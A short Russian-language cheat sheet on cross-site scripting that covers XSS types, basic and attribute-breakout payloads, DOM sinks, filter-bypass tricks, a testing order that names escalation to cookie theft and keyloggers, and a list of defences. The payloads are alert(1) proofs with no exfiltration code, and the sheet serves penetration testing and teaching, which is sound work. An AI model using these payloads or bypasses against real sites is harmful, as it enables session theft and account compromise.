# Cross-Site Scripting (XSS) — Шпаргалка

## Типы

| Тип | Где хранится payload | Когда выполняется |
|-----|----------------------|-------------------|
| **Reflected** | В запросе | Сразу в ответе |
| **Stored** | В БД / файле | Когда другой пользователь открывает страницу |
| **DOM-based** | Клиентский JS-sink | В браузере, часто без отражения на сервере |

## Основные payload'ы

### Базовые
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
```

### Атрибуты / события
```html
" onmouseover="alert(1)
' onfocus='alert(1)' autofocus='
javascript:alert(1)
```

### DOM-sink'и (примеры)
```js
document.write(...)
element.innerHTML = ...
jquery.html(...)
location / location.href / location.search
```

### Идеи обхода фильтров
```html
<scr<script>ipt>alert(1)</script>
<img src=x onerror="alert`1`">
<svg/onload=alert(1)>
<details open ontoggle=alert(1)>
```

## Порядок тестирования

1. Найти точку отражения (поиск, имя, комментарий, URL-параметр, заголовок)
2. Определить **контекст** (HTML body, attribute, JavaScript, URL)
3. Выйти из контекста
4. Выполнить простой payload (`alert`, `print`)
5. Эскалация (кража cookie, keylogger, CSRF через XSS)

## Защита

- Контекстное экранирование вывода (HTML, JS, URL, CSS)
- Content-Security-Policy (CSP)
- HttpOnly cookies
- Избегать опасных sink'ов (`innerHTML`, `document.write`, `eval`)
